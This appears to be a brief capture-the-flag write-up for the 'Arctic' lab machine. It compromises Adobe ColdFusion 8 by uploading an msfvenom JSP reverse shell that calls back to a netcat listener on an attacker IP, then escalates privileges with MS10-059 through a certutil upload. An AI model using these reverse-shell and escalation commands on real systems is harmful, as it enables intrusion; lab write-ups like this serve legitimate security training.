# Artic

NMap Scan

![image.png](Artic/image.png)

Looking on the web page on port 8500, it seems to be CloudFusion Adobe.

From Enumeration we can see the administrator path, and it has a version numberof CF8. 

![image.png](Artic/image%201.png)

There is a [metasploit](https://www.rapid7.com/db/modules/exploit/windows/http/coldfusion_fckeditor/) attack that can be done on CF8 and also it can be done with Python. 

Save the code from the following path to create a manual reverse shell and save it in this case as uploader.py:

[https://www.exploit-db.com/exploits/16788](https://www.exploit-db.com/exploits/16788)

And then

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST:10.10.14.4 LPORT=443 -f raw > shell.jsp
python uploader.py 10.10.10.11 8500 shell.jsp
nc -nvlp 443 #on another tab
```

With the enumeration, we can see that we are only a local user so we should be looking on how to elevate. 

```bash
net user
systeminfo
```

With the information from systeminfo we can start running on the background the vulnerability suggester to see if we can exploit a kernel or any other vulnerability. 

```bash
./windows-exploit-suggester.py --database 2020-04-17-mssb.xls --systeminfo sysinfo.txt
```

MS10-059 is available so we are able to do a chimichurri attack. 

Upload it on the windows machine with Python and certutil and run it, with netcat.